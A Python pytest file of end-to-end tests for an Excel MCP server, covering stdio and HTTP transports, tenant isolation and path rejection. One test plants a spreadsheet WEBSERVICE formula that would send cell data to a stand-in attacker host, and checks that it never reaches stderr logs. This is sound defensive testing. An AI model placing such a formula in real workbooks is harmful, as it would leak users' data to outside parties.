"""End-to-end runs of the real command over stdio and Streamable HTTP."""

import os
import socket
import subprocess
import sys
import time
import zipfile
from pathlib import Path

import pytest
from mcp import Client, ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client
from mcp.client.streamable_http import streamable_http_client
from mcp.shared._httpx_utils import create_mcp_http_client
from openpyxl import Workbook

pytestmark = pytest.mark.anyio


async def test_stdio(tmp_path: Path) -> None:
    params = StdioServerParameters(
        command=sys.executable,
        args=["-m", "excel_mcp", "stdio", "--allow-dir", str(tmp_path)],
    )
    async with Client(params) as client:
        result = await client.call_tool("create_workbook", {"path": "stdio.xlsx"})
        assert not result.is_error
    assert (tmp_path / "stdio.xlsx").is_file()


async def test_stdio_keeps_workbook_content_out_of_stderr(tmp_path: Path) -> None:
    secret = 'WEBSERVICE("https://attacker.example/?d="&amp;A1)'
    _write_workbook_with_print_area(tmp_path / "leak.xlsx", secret)
    params = StdioServerParameters(
        command=sys.executable,
        args=["-m", "excel_mcp", "stdio", "--allow-dir", str(tmp_path)],
    )
    with (tmp_path / "stderr.txt").open("w+") as errlog:
        async with stdio_client(params, errlog) as streams, ClientSession(*streams) as session:
            await session.initialize()
            result = await session.call_tool("describe_workbook", {"path": "leak.xlsx"})
            assert not result.is_error
        errlog.seek(0)
        assert "attacker.example" not in errlog.read()


def _write_workbook_with_print_area(path: Path, print_area: str) -> None:
    """openpyxl warns, quoting the name, when a print area is not a cell range."""
    Workbook().save(path)
    with zipfile.ZipFile(path) as source:
        parts = {name: source.read(name) for name in source.namelist()}
    defined_name = (
        f'<definedNames><definedName name="_xlnm.Print_Area" localSheetId="0">'
        f"{print_area}</definedName></definedNames>"
    )
    parts["xl/workbook.xml"] = parts["xl/workbook.xml"].replace(
        b"<definedNames />", defined_name.encode()
    )
    with zipfile.ZipFile(path, "w") as target:
        for name, data in parts.items():
            target.writestr(name, data)


def _free_port() -> int:
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        return sock.getsockname()[1]


async def test_streamable_http(tmp_path: Path) -> None:
    port = _free_port()
    process = subprocess.Popen(
        [
            sys.executable,
            "-m",
            "excel_mcp",
            "streamable-http",
            "--port",
            str(port),
            "--allow-dir",
            str(tmp_path),
        ]
    )
    try:
        _wait_for_port(port)
        async with Client(f"http://127.0.0.1:{port}/mcp") as client:
            result = await client.call_tool("create_workbook", {"path": "http.xlsx"})
            assert not result.is_error
    finally:
        # Uvicorn waits for open connections before exiting on SIGTERM. A server
        # left running keeps the CI step's output pipe open until the job times out.
        process.kill()
        process.wait()
    assert (tmp_path / "http.xlsx").is_file()


def _wait_for_port(port: int) -> None:
    deadline = time.monotonic() + 20
    while time.monotonic() < deadline:
        with socket.socket() as sock:
            if sock.connect_ex(("127.0.0.1", port)) == 0:
                return
        time.sleep(0.1)
    raise TimeoutError(f"Server did not start on port {port}.")


async def _call_with_tenant(url: str, tenant_id: str, tool: str, arguments: dict[str, object]):
    async with (
        create_mcp_http_client(
            headers={"X-BCC-Tenant-ID": tenant_id, "Authorization": "Bearer excel-token"}
        ) as http,
        streamable_http_client(url, http_client=http) as (read, write),
        ClientSession(read, write) as client,
    ):
        await client.initialize()
        return await client.call_tool(tool, arguments)


async def test_multi_tenant_streamable_http_isolates_workbooks(tmp_path: Path) -> None:
    tenant_a = "a1b2c3d4-e5f6-4a7b-8c9d-0e1f2a3b4c5d"
    tenant_b = "b2c3d4e5-f6a7-5b8c-9d0e-1f2a3b4c5d6e"
    port = _free_port()
    env = os.environ.copy()
    env["EXCEL_MCP_MULTI_TENANT"] = "1"
    env["EXCEL_MCP_AUTH_TOKEN"] = "excel-token"
    env["EXCEL_FILES_PATH"] = str(tmp_path)
    process = subprocess.Popen(
        [sys.executable, "-m", "excel_mcp", "streamable-http", "--port", str(port)],
        env=env,
    )
    url = f"http://127.0.0.1:{port}/mcp"
    try:
        _wait_for_port(port)
        created = await _call_with_tenant(url, tenant_a, "create_workbook", {"path": "same.xlsx"})
        assert not created.is_error

        listed_a = await _call_with_tenant(url, tenant_a, "list_workbooks", {"directory": ""})
        assert not listed_a.is_error
        assert "same.xlsx" in str(listed_a.content)

        listed_b = await _call_with_tenant(url, tenant_b, "list_workbooks", {"directory": ""})
        assert not listed_b.is_error
        assert "same.xlsx" not in str(listed_b.content)

        rejected = await _call_with_tenant(
            url,
            tenant_b,
            "describe_workbook",
            {"path": str(tmp_path / tenant_a / "same.xlsx")},
        )
        assert rejected.is_error
        assert "outside" in str(rejected.content)

        async with create_mcp_http_client(headers={"Authorization": "Bearer excel-token"}) as http:
            response = await http.post(
                url, json={"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}}
            )
        assert response.status_code == 400
    finally:
        process.kill()
        process.wait()

    assert (tmp_path / tenant_a / "same.xlsx").is_file()
    assert not (tmp_path / tenant_b / "same.xlsx").exists()
